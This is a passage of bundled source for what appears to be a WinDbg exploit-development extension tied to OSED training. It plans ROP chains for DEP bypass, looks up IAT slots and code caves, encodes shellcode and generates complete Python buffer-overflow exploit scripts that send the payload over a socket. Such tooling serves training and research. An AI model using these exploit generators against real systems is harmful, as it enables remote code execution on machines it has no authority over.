        return { action: first, orphans: optionalFlag(args[1], "orphans") };
      case "export":
        return { action: first, path: optionalString(typeof args[1] === "string" && args[1] ? args[1] : args[2], "path") };
      case "guided":
      case "observe":
        return {
          mode: first,
          chain: chainWords(args[1]),
          api: optionalString(args[2], "api"),
          postcondition: optionalFlag(args[3], "checkDep")
        };
      default:
        throw new Error(`Unknown mode or action "${String(args[0])}". Usage: ${USAGE}`);
    }
  }
  function executionProblem(session) {
    var _a, _b;
    if (session.state === "UNVERIFIED" || session.state === "STALE_TARGET") {
      const detail = (_a = session.events[session.events.length - 1]) == null ? void 0 : _a.detail;
      const reason = (_b = detail == null ? void 0 : detail.reason) != null ? _b : Array.isArray(detail == null ? void 0 : detail.reasons) ? detail.reasons.join("; ") : detail == null ? void 0 : detail.status;
      return `Proof stopped, do not continue with g: ${String(reason != null ? reason : "unknown reason")}`;
    }
    const last = session.observations[session.observations.length - 1];
    if (session.state === "FAILED" || (last == null ? void 0 : last.outcome) === "UNEXPECTED_STOP") return last == null ? void 0 : last.reason;
    if (session.state === "EXECUTION_COMPLETE" && session.executionStatus === "UNVERIFIED") {
      const reasons = [
        ...session.baselineFingerprint.incompleteReasons,
        ...session.plan.incompleteReasons,
        ...session.observations.flatMap((entry) => entry.assertions.filter((assertion) => assertion.status === "UNVERIFIED").map((assertion) => `${assertion.subject} at checkpoint ${entry.checkpointId}: ${assertion.reason}`))
      ];
      return reasons.length > 0 ? reasons.join("; ") : void 0;
    }
    return void 0;
  }
  function createRopProveCommand(dependencies) {
    const controller = new ProofController(dependencies);
    return (...args) => {
      var _a, _b;
      if (args.length === 1 && args[0] === "help") return dependencies.help("rop.prove");
      let options;
      let outcome;
      try {
        options = commandOptions(args);
        outcome = controller.execute(options);
      } catch (error2) {
        outcome = { success: false, error: error2 instanceof Error ? error2.message : String(error2) };
      }
      const rows = [];
      if (outcome.error) {
        rows.push({ Error: outcome.error });
      } else if (outcome.history) {
        for (const session of outcome.history) {
          rows.push({
            Session: session.id,
            State: session.state,
            Execution: session.executionStatus,
            Objective: session.objectiveStatus,
            Checkpoint: `${session.checkpointIndex}/${session.plan.checkpoints.length}`
          });
        }
        if (rows.length === 0) rows.push({ Session: "none", State: "IDLE", Execution: "UNVERIFIED", Objective: "UNVERIFIED", Checkpoint: "0/0" });
      } else if (outcome.session) {
        const session = outcome.session;
        rows.push({
          Session: session.id,
          State: session.state,
          Execution: session.executionStatus,
          Objective: session.objectiveStatus,
          Checkpoint: `${session.checkpointIndex}/${session.plan.checkpoints.length}`,
          Gadgets: `${session.plan.steps.filter((step) => step.kind === "gadget").length} of ${session.plan.steps.length} words`,
          Next: session.ownedBreakpoint ? `0x${session.ownedBreakpoint.address.toString(16).toUpperCase().padStart(8, "0")}` : "none",
          Reason: (_a = executionProblem(session)) != null ? _a : session.objectiveReason
        });
      } else if (outcome.orphanResults) {
        for (const result3 of outcome.orphanResults) rows.push({ Session: "orphan", State: result3.status, Execution: "UNVERIFIED", Objective: "UNVERIFIED", Checkpoint: "n/a" });
      }
      dependencies.renderRows("ROP Proof", rows);
      const errors = outcome.error ? [outcome.error] : [];
      dependencies.setResult({
        command: "rop.prove",
        args: __spreadValues({}, options),
        success: outcome.success,
        findings: [outcome],
        warnings: ((_b = outcome.session) == null ? void 0 : _b.executionStatus) === "UNVERIFIED" ? ["Execution remains UNVERIFIED.", ...outcome.session.plan.incompleteReasons] : [],
        errors
      });
      return toDxResult("ROP Proof", rows);
    };
  }

  // src/rop/generate_python.ts
  function formatExploitPython(input) {
    var _a, _b;
    const { strategyName, explicitOffset, triageOffset, chainPlan, bufAddr, iatSlotAddr, frameSpec, badchars, encodedShellcode, shellcodeHex, pointerSize } = input;
    const pythonLines = [];
    pythonLines.push("#!/usr/bin/env python3");
    pythonLines.push(`# ${strategyName} DEP bypass exploit \u2014 generated by osed-windbg rop.generate()`);
    pythonLines.push("import socket");
    pythonLines.push("from struct import pack");
    pythonLines.push("");
    pythonLines.push("# ---- Configuration ----");
    pythonLines.push(`target_host = "192.168.1.100"  # TODO: set target`);
    pythonLines.push(`target_port = 9999             # TODO: set port`);
    pythonLines.push(`total_length = 5000             # TODO: set buffer size`);
    if (explicitOffset !== void 0) {
      pythonLines.push(`offset = ${Number(explicitOffset)}                  # EIP offset from triage/pattern_offset`);
    } else if (triageOffset !== void 0) {
      pythonLines.push(`offset = ${triageOffset}                  # EIP offset auto-captured from last triage() pattern match \u2014 verify`);
    } else {
      pythonLines.push(`offset = 0                     # TODO: set EIP offset from triage/pattern_offset`);
    }
    pythonLines.push("");
    const genPtrSize = pointerSize;
    const genPackFmt = packFormat(genPtrSize);
    if (chainPlan == null ? void 0 : chainPlan.success) {
      pythonLines.push("# ---- ROP Chain ----");
      pythonLines.push('rop = b""');
      for (const step of chainPlan.steps) {
        const word = step.kind === "gadget" ? hexWord(step.address, genPtrSize) : (_a = step.placeholder) != null ? _a : hexWord(step.value, genPtrSize);
        pythonLines.push(`rop += pack("${genPackFmt}", ${word})  # ${step.comment}`);
      }
      pythonLines.push("");
    } else {
      pythonLines.push("# ---- ROP Chain (could not auto-build \u2014 see warnings) ----");
      pythonLines.push('rop = b""');
      pythonLines.push(`# TODO: Build chain manually with rop.slot_call("${bufAddr}", "${iatSlotAddr !== void 0 ? hex32(iatSlotAddr) : "IAT_SLOT"}", "${frameSpec}", "${badchars.map((b) => b.toString(16).padStart(2, "0")).join(" ")}")`);
      pythonLines.push("");
    }
    if (encodedShellcode) {
      const combined = encodedShellcode.combined;
      const pyBytes = combined.map((b) => `\\x${(b & 255).toString(16).padStart(2, "0")}`).join("");
      pythonLines.push("# ---- Encoded Shellcode ----");
      pythonLines.push(`# XOR key: ${encodedShellcode.keyHex}, stub: ${encodedShellcode.stubSize} bytes, payload: ${encodedShellcode.encodedSize} bytes`);
      const CHUNK = 60;
      const fullStr = `b"${pyBytes}"`;
      if (fullStr.length <= 100) {
        pythonLines.push(`shellcode = ${fullStr}`);
      } else {
        pythonLines.push('shellcode = b""');
        for (let i = 0; i < combined.length; i += CHUNK) {
          const chunk = combined.slice(i, i + CHUNK);
          const chunkStr = chunk.map((b) => `\\x${(b & 255).toString(16).padStart(2, "0")}`).join("");
          pythonLines.push(`shellcode += b"${chunkStr}"`);
        }
      }
      pythonLines.push("");
    } else if (shellcodeHex.trim().length > 0) {
      pythonLines.push("# ---- Shellcode (encoding failed \u2014 see warnings) ----");
      pythonLines.push(`shellcode = b""  # TODO: encode manually with encode("${shellcodeHex.slice(0, 20)}...", badchars)`);
      pythonLines.push("");
    } else {
      pythonLines.push("# ---- Shellcode ----");
      pythonLines.push('shellcode = b""  # TODO: paste msfvenom output or use encode()');
      pythonLines.push("");
    }
    pythonLines.push("# ---- NOP sled (optional) ----");
    pythonLines.push('nops = b"\\x90" * 16');
    pythonLines.push("");
    pythonLines.push("# ---- Assemble payload ----");
    pythonLines.push('padding = b"A" * offset');
    pythonLines.push("# The EIP overwrite: first gadget of the ROP chain");
    if ((chainPlan == null ? void 0 : chainPlan.success) && chainPlan.steps.length > 0) {
      const eipStep = chainPlan.steps[0];
      const eipWord = eipStep.kind === "gadget" ? hexWord(eipStep.address, genPtrSize) : (_b = eipStep.placeholder) != null ? _b : hexWord(eipStep.value, genPtrSize);
      pythonLines.push(`eip = pack("${genPackFmt}", ${eipWord})  # ${eipStep.comment}`);
      pythonLines.push(`# rop[${genPtrSize}:] is the rest of the chain (eip already consumed the first word)`);
      pythonLines.push(`chain_body = rop[${genPtrSize}:]`);
    } else {
      pythonLines.push(`eip = pack("${genPackFmt}", 0x41414141)  # TODO: first gadget address`);
      pythonLines.push("chain_body = rop");
    }
    pythonLines.push("");
    pythonLines.push("payload = padding + eip + chain_body + nops + shellcode");
    pythonLines.push('payload += b"C" * (total_length - len(payload))');
    pythonLines.push("");
    pythonLines.push("# ---- Send ----");
    pythonLines.push("s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)");
    pythonLines.push("s.connect((target_host, target_port))");
    pythonLines.push("# s.recv(1024)  # banner");
    pythonLines.push("s.send(payload)");
    pythonLines.push("s.close()");
    pythonLines.push(`print(f"[*] Sent {len(payload)} bytes to {target_host}:{target_port}")`);
    return pythonLines;
  }

  // src/commands/rop_generate.ts
  function createRopGenerateCommand(dependencies) {
    const API_IAT_NAMES = {
      VirtualProtect: "VirtualProtect",
      VirtualAlloc: "VirtualAlloc",
      WriteProcessMemory: "WriteProcessMemory",
      VirtualProtectEx: "VirtualProtectEx",
      VirtualAllocEx: "VirtualAllocEx",
      WinExec: "WinExec"
    };
    return (...args) => {
      var _a, _b, _c, _d, _e, _f, _g, _h, _i, _j;
      if (args.length === 1 && args[0] === "help") {
        return dependencies.help("rop.generate");
      }
      if (getPointerSize() !== 4) {
        const message = "rop.generate supports x86 targets only; its call frame and addresses are DWORD based.";
        const rows2 = [{ Error: message }];
        dependencies.renderRows("Exploit Builder", rows2);
        dependencies.setResult({ command: "rop.generate", args: {}, success: false, findings: [], warnings: [], errors: [message] });
        return toDxResult("Exploit Builder", rows2);
      }
      const currentRopCorpus2 = dependencies.getCorpus();
      if (!currentRopCorpus2) {
        const rows2 = [{ Error: dependencies.noCorpusMessage }];
        dependencies.renderRows("Exploit Builder", rows2);
        return toDxResult("Exploit Builder", rows2);
      }
      const exploitStale = dependencies.staleCorpusGuard("Exploit Builder", "rop.generate");
      if (exploitStale) return exploitStale;
      const options = isPlainObject(args[0]) ? args[0] : { api: args[0], shellcode: args[1], badchars: args[2], module: args[3], offset: args[4] };
      const DEP_BYPASS_APIS = ["VirtualProtect", "VirtualAlloc", "WriteProcessMemory", "VirtualProtectEx", "VirtualAllocEx"];
      const isDwordBadcharFree = (value, bad) => {
        if (bad.length === 0) return true;
        const badSet = new Set(bad.map((b) => b & 255));
        const v = value >>> 0;
        for (let i = 0; i < 4; i++) if (badSet.has(v >>> i * 8 & 255)) return false;
        return true;
      };
      const badchars = dependencies.parseBadcharsOption(options.badchars);
      const preferredModule = typeof options.module === "string" ? options.module.trim().toLowerCase() : void 0;
      const isStableAddr = dependencies.buildStableAddressPredicate();
      const discoverIatSlot = (apiName) => {
        var _a2;
        const iatName = API_IAT_NAMES[apiName];
        if (!iatName) return void 0;
        try {
          const dxResult = dependencies.findIat(iatName);
          if (!(dxResult == null ? void 0 : dxResult.rows) || dxResult.rows.length === 0) return void 0;
          const parsed = [];
          for (let i = 0; i < dxResult.rows.length; i++) {
            const row = dxResult.rows[i];
            const match = /0x([0-9a-fA-F]+)/i.exec(String((_a2 = row.Slot) != null ? _a2 : ""));
            if (!match) continue;
            const slot = parseInt(match[1], 16) >>> 0;
            const owner = typeof row.Owner === "string" ? row.Owner : void 0;
            parsed.push({
              slot,
              stable: isStableAddr(BigInt(slot)),
              clean: isDwordBadcharFree(slot, badchars),
              owner,
              index: i
            });
          }
          if (parsed.length === 0) return void 0;
          const ownerMatches = (owner) => preferredModule !== void 0 && owner !== void 0 && owner.toLowerCase().includes(preferredModule);
          const score = (r) => (r.stable ? 4 : 0) + (r.clean ? 2 : 0) + (ownerMatches(r.owner) ? 1 : 0);
          parsed.sort((a, b) => score(b) - score(a) || a.index - b.index);
          const best = parsed[0];
          return { slot: best.slot, stable: best.stable, clean: best.clean, owner: best.owner };
        } catch (e) {
        }
        return void 0;
      };
      const isAutoApi = String((_a = options.api) != null ? _a : "").toLowerCase() === "auto";
      let strategyName;
      if (isAutoApi) {
        section("API Auto-Selection");
        info("Evaluating DEP bypass candidates...");
        const candidates2 = rankApiCandidates(DEP_BYPASS_APIS, (apiName) => {
          var _a2;
          const found = discoverIatSlot(apiName);
          return { slot: found == null ? void 0 : found.slot, slotClean: (_a2 = found == null ? void 0 : found.clean) != null ? _a2 : false };
        });
        for (const c of candidates2) {
          const status = c.iatSlot !== void 0 ? `${hex32(c.iatSlot)}${c.slotClean ? "" : " [BADCHAR]"}` : "not found";
          const marker = c === candidates2[0] ? " \u2190 SELECTED" : "";
          info(`  ${c.api.padEnd(20)} IAT: ${status.padEnd(24)} Score: ${String(c.score).padStart(3)}  (${c.reasons.join("; ")})${marker}`);
        }
        const best = candidates2[0];
        if (best.iatSlot === void 0) {
          warn("No API found in IAT. The selected candidate will require a manual iatSlot override.");
        }
        strategyName = best.api;
        info(`Selected: ${strategyName} (score ${best.score})`);
      } else {
        strategyName = normalizeExploitStrategy(String((_b = options.api) != null ? _b : "VirtualAlloc"));
        if (!strategyName || strategyName === "Stack Pivot" || strategyName === "LoadLibraryA" || strategyName === "GetProcAddress") {
          const rows2 = [{
            Error: "rop.generate supports VirtualProtect, VirtualAlloc, WriteProcessMemory, WinExec, Ex variants, or 'auto'. Got: " + String((_c = options.api) != null ? _c : "(none)")
          }];
          dependencies.renderRows("Exploit Builder", rows2);
          return toDxResult("Exploit Builder", rows2);
        }
      }
      const shellcodeHex = String((_d = options.shellcode) != null ? _d : "");
      const entrySkew = Number((_e = options.entrySkew) != null ? _e : 0);
      const allWarnings = [];
      const allErrors = [];
      section(`Exploit Builder \u2014 ${strategyName}`);
      let iatSlotAddr;
      if (options.iatSlot !== void 0) {
        iatSlotAddr = Number(options.iatSlot) >>> 0;
        info(`IAT slot: ${hex32(iatSlotAddr)} (user-supplied)`);
      } else {
        const found = discoverIatSlot(strategyName);
        iatSlotAddr = found == null ? void 0 : found.slot;
        if ((found == null ? void 0 : found.slot) !== void 0) {
          const ownerNote = found.owner ? `, owner ${found.owner}` : "";
          info(`IAT slot: ${hex32(found.slot)} (auto-discovered for ${strategyName}${ownerNote})`);
          if (!found.stable) {
            const warning = `Auto-discovered IAT slot ${hex32(found.slot)} is in a module that relocates under ASLR; its address will change between runs. Pass a slot in a non-relocating module via iatSlot, or run sc.iat_find("${strategyName}") to choose one.`;
            allWarnings.push(warning);
            warn(warning);
          }
          if (!found.clean) {
            const warning = `Auto-discovered IAT slot ${hex32(found.slot)} contains a bad character; it cannot be written as a chain operand. Pass a clean slot via iatSlot, or run sc.iat_find("${strategyName}").`;
            allWarnings.push(warning);
            warn(warning);
          }
        } else {
          allWarnings.push(`Could not auto-discover IAT slot for ${strategyName}. Pass iatSlot manually, or run: dx @$osed().sc.iat_find("${strategyName}")`);
          warn(`IAT slot not found \u2014 use iatSlot parameter or run sc.iat_find("${strategyName}")`);
        }
      }
      let bufAddr;
      if (options.buf !== void 0) {
        bufAddr = typeof options.buf === "number" ? `0x${(options.buf >>> 0).toString(16).padStart(8, "0")}` : String(options.buf).trim();
        info(`Buffer: ${bufAddr} (user-supplied)`);
      } else {
        let bufDiscoveryError;
        try {
          const cavesResult = dependencies.executeCommand("code_caves", {
            module: options.module,
            minSize: 512,
            maxResults: 5
          });
          if (cavesResult.success && cavesResult.findings.length > 0) {
            const cave = cavesResult.findings.find(
              (c) => c.writable === true
            );
            if (cave) {
              const caveAddr = String((_f = cave.address) != null ? _f : "");
              const addrMatch = /0x([0-9a-fA-F]+)/i.exec(caveAddr);
              if (addrMatch) {
                bufAddr = `0x${addrMatch[1]}`;
                const caveSize = (_g = cave.size) != null ? _g : "?";
                info(`Buffer: ${bufAddr} (code cave, ${caveSize} bytes, module: ${(_h = cave.module) != null ? _h : "?"})`);
              }
            } else {
              allWarnings.push("Code caves found but none confirmed writable. Pass buf address, or verify with !vprot.");
              warn("Code caves found but none writable \u2014 use buf parameter or verify with !vprot");
            }
          }
        } catch (err) {
          bufDiscoveryError = err instanceof Error ? err.message : String(err);
        }
        if (!bufAddr) {
          const reason = bufDiscoveryError ? ` (code_caves error: ${bufDiscoveryError})` : "";
          allWarnings.push(`Could not auto-discover writable buffer${reason}. Pass buf address, or run: dx @$osed().code_caves(module)`);
          warn("Writable buffer not found \u2014 use buf parameter or run code_caves()");
          bufAddr = "BUF";
        }
      }
      let retGadgetAddr;
      let retGadgetSeq = "";
      const jmpEspCandidates = currentRopCorpus2.query({
        capability: "DISPATCH_JMP_REGISTER",
        executableOnly: true
      });
      const jmpEsp = jmpEspCandidates.find((g) => {
        const cap = g.capabilities.find((c) => c.kind === "DISPATCH_JMP_REGISTER");
        return cap && cap.register === "esp";
      });
      if (jmpEsp) {
        retGadgetAddr = firstKnownAddress(jmpEsp);
        retGadgetSeq = jmpEsp.instructions.map((i) => i.normalizedText || i.originalText).join(" ; ");
      }
      let retAddrWord;
      if (options.retAddr !== void 0) {
        const ra = typeof options.retAddr === "number" ? `0x${(options.retAddr >>> 0).toString(16)}` : String(options.retAddr).trim();
        if (/^(0x)?[0-9a-fA-F]+$/.test(ra)) {
          retAddrWord = { value: parseInt(ra.replace(/^0x/i, ""), 16) >>> 0, comment: "return address (user-supplied)" };
        } else {
          retAddrWord = { placeholder: ra.toUpperCase(), comment: "return address (user-supplied placeholder)" };
        }
      } else if (retGadgetAddr !== void 0) {
        retAddrWord = { value: Number(retGadgetAddr), comment: `return via: ${retGadgetSeq}` };
        info(`Return gadget: ${hex32(retGadgetAddr)} \u2014 ${retGadgetSeq}`);
      } else {
        retAddrWord = { placeholder: "RETADDR", comment: "return address \u2014 find jmp esp or similar" };
        allWarnings.push("No jmp esp gadget found for post-call return. Supply retAddr or find one with: rop.query({capability: 'DISPATCH_JMP_REGISTER'})");
        warn("No jmp esp found \u2014 supply retAddr or query the corpus");
      }
      let writableWord;
      if (options.writable !== void 0) {
        writableWord = { value: Number(options.writable) >>> 0, comment: "writable dword (out-param sink)" };
      } else {
        const bufParsed = /^0x([0-9a-fA-F]+)$/i.exec(bufAddr);
        if (bufParsed) {
          writableWord = { value: parseInt(bufParsed[1], 16) + 256 >>> 0, comment: "writable dword (BUF+0x100, out-param sink)" };
        } else {
          writableWord = { placeholder: "WRITABLE", comment: "any writable dword for out-param" };
        }
      }
      const frame = buildExploitFrame(strategyName, retAddrWord, writableWord);
      const frameSpec = frame.map((w) => {
        if (w.derefSlot !== void 0) return `[${hex32(w.derefSlot)}]`;
        if (w.placeholder) return w.placeholder;
        return hex32(w.value);
      }).join(" ");
      let chainPlan;
      if (iatSlotAddr !== void 0) {
        chainPlan = planSlotDispatch(
          currentRopCorpus2,
          /^0x[0-9a-fA-F]+$/i.test(bufAddr) ? { value: parseInt(bufAddr.replace(/^0x/i, ""), 16) >>> 0 } : { placeholder: bufAddr.toUpperCase() },
          iatSlotAddr,
          frame,
          badchars,
          dependencies.buildStableAddressPredicate(),
          entrySkew
        );
        if (chainPlan.success) {
          info(`Chain: ${chainPlan.steps.length} steps, ${chainPlan.stackBytes} bytes`);
          if (chainPlan.placeholders.length > 0) {
            info(`Placeholders to resolve: ${chainPlan.placeholders.join(", ")}`);
          }
        } else {
          for (const u of chainPlan.unsatisfied) {
            allWarnings.push(u);
            warn(u);
          }
        }
      }
      let encodeResult;
      if (shellcodeHex.trim().length > 0) {
        try {
          const encResult = dependencies.executeCommand("encode", {
            shellcode: shellcodeHex,
            exclude: badchars.length > 0 ? badchars : [0, 10, 13]
          });
          if (encResult.success && encResult.findings.length > 0) {
            encodeResult = encResult.findings[0];
            info(`Shellcode: ${encodeResult.totalSize} bytes (key: ${encodeResult.keyHex}, stub: ${encodeResult.stubSize} bytes)`);
          } else {
            for (const e of encResult.errors) allErrors.push(e);
            for (const w of encResult.warnings) allWarnings.push(w);
          }
        } catch (err) {
          allWarnings.push(`Shellcode encoding failed: ${err instanceof Error ? err.message : String(err)}`);
        }
      }
      section("Python Exploit");
      const pythonLines = formatExploitPython({
        strategyName,
        explicitOffset: options.offset,
        triageOffset: options.offset === void 0 ? dependencies.getEipOffset() : void 0,
        chainPlan,
        bufAddr,
        iatSlotAddr,
        frameSpec,
        badchars,
        encodedShellcode: encodeResult,
        shellcodeHex,
        pointerSize: getPointerSize()
      });
      for (const line of pythonLines) {
        print(line);
      }
      for (const w of allWarnings) warn(w);
      for (const e of allErrors) error(e);
      const rows = [
        {
          API: strategyName,
          "IAT Slot": iatSlotAddr !== void 0 ? hex32(iatSlotAddr) : "not found",
          Buffer: bufAddr,
          Chain: (chainPlan == null ? void 0 : chainPlan.success) ? `${chainPlan.steps.length} steps` : "incomplete",
          Shellcode: encodeResult ? `${encodeResult.totalSize} bytes` : "none",
          Return: retGadgetAddr !== void 0 ? hex32(retGadgetAddr) : "placeholder"
        }
      ];
      dependencies.renderRows("Exploit Builder", rows);
      dependencies.setResult({
        command: "rop.generate",
        args: __spreadProps(__spreadValues({}, options), { resolvedApi: strategyName }),
        success: ((_i = chainPlan == null ? void 0 : chainPlan.success) != null ? _i : false) && allErrors.length === 0,
        findings: [{ python: pythonLines, chain: chainPlan, encode: encodeResult }],
        warnings: allWarnings,
        errors: allErrors
      });
      if ((chainPlan == null ? void 0 : chainPlan.success) && chainPlan.steps.length > 0) {
        dependencies.saveProofInput({ chain: chainPlan.steps, corpus: currentRopCorpus2, api: strategyName });
      }
      dependencies.emitNextSteps("rop.generate", (_j = chainPlan == null ? void 0 : chainPlan.success) != null ? _j : false);
      return toDxResult("Exploit Builder", rows);
    };
  }

  // src/rop/corpus_report.ts
  function normalizedIdentity(value) {
    return (value != null ? value : "?").replace(/\\/g, "/").split("/").pop().toLowerCase();
  }
  function normalizedStem(value) {
    return normalizedIdentity(value).replace(/\.(dll|exe|ocx|sys)$/i, "");
  }
  function matchingModule(modules, name) {
    var _a;
    const identity = normalizedIdentity(name);
    return (_a = modules.find((module) => normalizedIdentity(module.name) === identity)) != null ? _a : modules.find((module) => normalizedStem(module.name) === normalizedStem(name));
  }
  function capabilityLabel(gadget) {
    var _a, _b, _c, _d, _e, _f, _g, _h;
    const capabilities = gadget.capabilities;
    const pivot = capabilities.find((cap) => cap.kind === "STACK_PIVOT");
    if (pivot) {
      const instructionText = gadget.instructions.map((instruction) => instruction.normalizedText || instruction.originalText).join(" ");
      const register2 = gadget.instructions.some((instruction) => instruction.mnemonic === "leave") ? "ebp" : (_a = instructionText.match(/\b(?:xchg|mov)\s+esp\s*,\s*([a-z]{3})\b/i)) == null ? void 0 : _a[1];
      return "PIVOT(" + ((_b = register2 == null ? void 0 : register2.toUpperCase()) != null ? _b : "?") + ")";
    }
    const loads = [...new Set(capabilities.filter((cap) => cap.kind === "LOAD_REGISTER" && cap.register).map((cap) => cap.register.toUpperCase()))];
    if (loads.length > 0) return "LOAD(" + loads.join(",") + ")";
    const jump = capabilities.find((cap) => cap.kind === "DISPATCH_JMP_REGISTER");
    if (jump) return "JMP(" + ((_d = (_c = jump.register) == null ? void 0 : _c.toUpperCase()) != null ? _d : "?") + ")";
    const write2 = capabilities.find((cap) => cap.kind === "MEMORY_WRITE");
    if (write2) return "WRITE(" + ((_f = (_e = write2.register) == null ? void 0 : _e.toUpperCase()) != null ? _f : "?") + ")";
    if (capabilities.some((cap) => cap.kind === "STACK_ADJUST")) return "ADJUST(ESP)";
    return (_h = (_g = capabilities[0]) == null ? void 0 : _g.kind) != null ? _h : "?";
  }
  function espDelta(gadget) {
    if (gadget.categories.includes("STACK_PIVOT")) return "DYN";
    const field = gadget.semanticSummary.summary.stackDelta;
    if (field.values.unknown || field.values.conservative.size > 0 || field.values.exact.size !== 1) return "?";
    const value = [...field.values.exact][0];
    return value > 0 ? "+" + value : String(value);
  }
  function hex3(value, width) {
    return "0x" + value.toString(16).toUpperCase().padStart(width, "0");
  }
  function pad2(value, width) {
    return value + " ".repeat(Math.max(0, width - value.length));
  }
  function validationLabel(validation) {
    return validation === "sampled" ? "SAMPLED" : validation === "unverified" ? "UNVERIFIED" : "?";
  }
  function originLabel(origin) {
    return origin === "live" ? "LIVE" : origin === "imported" ? "IMPORTED" : "RP++";
  }
  function formatCorpusReport(index, options) {
    var _a, _b, _c;
    const addressWidth = options.pointerSize * 2;
    const modules = (_a = options.modules) != null ? _a : [];
    const groups = /* @__PURE__ */ new Map();
    for (const gadget of index.gadgets) {
      gadget.locations.forEach((location, locationIndex) => {
        var _a2;
        const key2 = normalizedIdentity(location.module);
        const group = (_a2 = groups.get(key2)) != null ? _a2 : [];
        group.push({ gadget, locationIndex });
        groups.set(key2, group);
      });
    }
    const badchars = options.badchars === void 0 ? "?" : options.badchars.length === 0 ? "none" : options.badchars.map((byte) => byte.toString(16).toUpperCase().padStart(2, "0")).join(" ");
    const lines = [
      "=== OSED ROP CORPUS ===",
      "Architecture: " + (options.pointerSize === 4 ? "x86" : "x64"),
      "Corpus: " + originLabel(options.origin) + " | Validation: " + validationLabel(options.validation),
      "Gadgets: " + [...groups.values()].reduce((total, group) => total + group.length, 0) + " | Modules: " + groups.size,
      "Badchars: " + badchars
    ];
    if (groups.size === 0) {
      lines.push("", "No gadgets in corpus.");
      return lines.join("\n");
    }
    for (const [identity, entries] of [...groups.entries()].sort(([left], [right]) => left < right ? -1 : left > right ? 1 : 0)) {
      const metadata = matchingModule(modules, entries[0].gadget.locations[entries[0].locationIndex].module);
      const moduleName = (_c = (_b = metadata == null ? void 0 : metadata.name) != null ? _b : entries[0].gadget.locations[entries[0].locationIndex].module) != null ? _c : "?";
      const rows = entries.map(({ gadget, locationIndex }) => {
        const location = gadget.locations[locationIndex];
        const va = location.virtualAddress === void 0 ? void 0 : BigInt(location.virtualAddress);
        return {
          va,
          rva: va === void 0 || (metadata == null ? void 0 : metadata.base) === void 0 ? void 0 : va - metadata.base,
          instructions: gadget.instructions.map((instruction) => instruction.normalizedText || instruction.originalText).join(" ; "),
          capability: capabilityLabel(gadget),
          esp: espDelta(gadget)
        };
      }).sort((left, right) => {
        var _a2, _b2, _c2, _d, _e, _f, _g, _h;
        return ((_b2 = (_a2 = left.rva) != null ? _a2 : left.va) != null ? _b2 : BigInt(-1)) < ((_d = (_c2 = right.rva) != null ? _c2 : right.va) != null ? _d : BigInt(-1)) ? -1 : ((_f = (_e = left.rva) != null ? _e : left.va) != null ? _f : BigInt(-1)) > ((_h = (_g = right.rva) != null ? _g : right.va) != null ? _h : BigInt(-1)) ? 1 : left.instructions < right.instructions ? -1 : left.instructions > right.instructions ? 1 : 0;
      });
      const rendered = rows.map((row) => ({
        va: row.va === void 0 ? "?" : hex3(row.va, addressWidth),
        rva: row.rva === void 0 ? "?" : "+" + row.rva.toString(16).toUpperCase().padStart(Math.max(1, addressWidth - 2), "0"),
        instructions: row.instructions,
        capability: row.capability,
        esp: row.esp
      }));
      const widths = {
        va: Math.max(2, ...rendered.map((row) => row.va.length)),
        rva: Math.max(3, ...rendered.map((row) => row.rva.length)),
        instructions: Math.max(12, ...rendered.map((row) => row.instructions.length)),
        capability: Math.max(10, ...rendered.map((row) => row.capability.length)),
        esp: Math.max(3, ...rendered.map((row) => row.esp.length))
      };
      lines.push(
        "",
        "MODULE: " + moduleName,
        "Base: " + ((metadata == null ? void 0 : metadata.base) === void 0 ? "?" : hex3(metadata.base, addressWidth)) + " | ASLR: " + ((metadata == null ? void 0 : metadata.aslr) === "enabled" ? "ON" : (metadata == null ? void 0 : metadata.aslr) === "disabled" ? "OFF" : "?") + " | Gadgets: " + rendered.length,
        "",
        pad2("VA", widths.va) + "  " + pad2("RVA", widths.rva) + "  " + pad2("INSTRUCTIONS", widths.instructions) + "  " + pad2("CAPABILITY", widths.capability) + "  ESP",
        "-".repeat(widths.va) + "  " + "-".repeat(widths.rva) + "  " + "-".repeat(widths.instructions) + "  " + "-".repeat(widths.capability) + "  " + "-".repeat(widths.esp),
        ...rendered.map((row) => pad2(row.va, widths.va) + "  " + pad2(row.rva, widths.rva) + "  " + pad2(row.instructions, widths.instructions) + "  " + pad2(row.capability, widths.capability) + "  " + row.esp)
      );
    }
    return lines.join("\n");
  }

  // src/index.ts
  var registry = new CommandRegistry();
  var osed = {};
  var lastResult;
  var currentRopCorpus;
  var pendingImportedCorpus;
  var corpusOrigin = "rpplus";
  var corpusValidation = "unknown";
  var corpusBadchars;
  var corpusGeneration = 0;
  var nextRopPlanId = 1;
  var ropPlans = /* @__PURE__ */ new Map();
  var corpusModules = [];
  var ropEmitter = new RankedSemanticEmitter();
  var cachedExploitState;
  var cachedEipOffset;
  var proofSessionStore = new ProofSessionStore();
  var lastGeneratedProofInput;
  var NO_ROP_CORPUS_MESSAGE = "No active ROP corpus. Run rop.scan(...) or rop.scan_live(...), or validate an imported corpus with rop.corpus.validate().";
  var NO_EXPLOIT_STATE_MESSAGE = "No exploit state available. Run triage() first to capture crash state.";
  function buildExploitStateFromTriage(findings) {
    var _a, _b;
    const control = findings.control;
    const stack = findings.stack;
    const seh = findings.seh;
    const badcharStats = findings.badchars;
    const ipControlled = (control == null ? void 0 : control.ipControlled) === true;
    let mechanism = "saved-ret";
    if ((seh == null ? void 0 : seh.overwritten) === "yes") {
      mechanism = "seh";
    }
    const badchars = (badcharStats != null ? badcharStats : []).filter((entry) => typeof entry.byte === "number").map((entry) => entry.byte & 255);
    const sp = stack == null ? void 0 : stack.sp;
    const spValue = sp !== void 0 && sp !== null ? Number(sp) : void 0;
    const landing2 = stack == null ? void 0 : stack.landing;
    const landingBytes = landing2 == null ? void 0 : landing2.bytes;
    const controlledAfterEsp = (_a = landingBytes == null ? void 0 : landingBytes.length) != null ? _a : 0;
    const registers = {};
    const regEntries = control == null ? void 0 : control.registers;
    if (Array.isArray(regEntries)) {
      for (const entry of regEntries) {
        const name = (_b = entry.name) == null ? void 0 : _b.toLowerCase();
        if (name && name !== "eip" && name !== "esp") {
          registers[name] = { kind: "unknown" };
        }
      }
    }
    return {
      control: {
        mechanism,
        instructionPointerControlled: ipControlled
      },
      stack: {
        espAtControl: spValue,
        controlledBeforeEsp: 0,
        controlledAfterEsp,
        contiguousControlledBytes: controlledAfterEsp,
        readable: true,
        writable: true,
        executable: typeof (stack == null ? void 0 : stack.stackExecutable) === "boolean" ? stack.stackExecutable : false
      },
      registers,
      constraints: {
        badchars,
        apiResolution: "either"
      },
      // Drives architecture-aware synthesis: pointerSize 8 routes synthesize() to
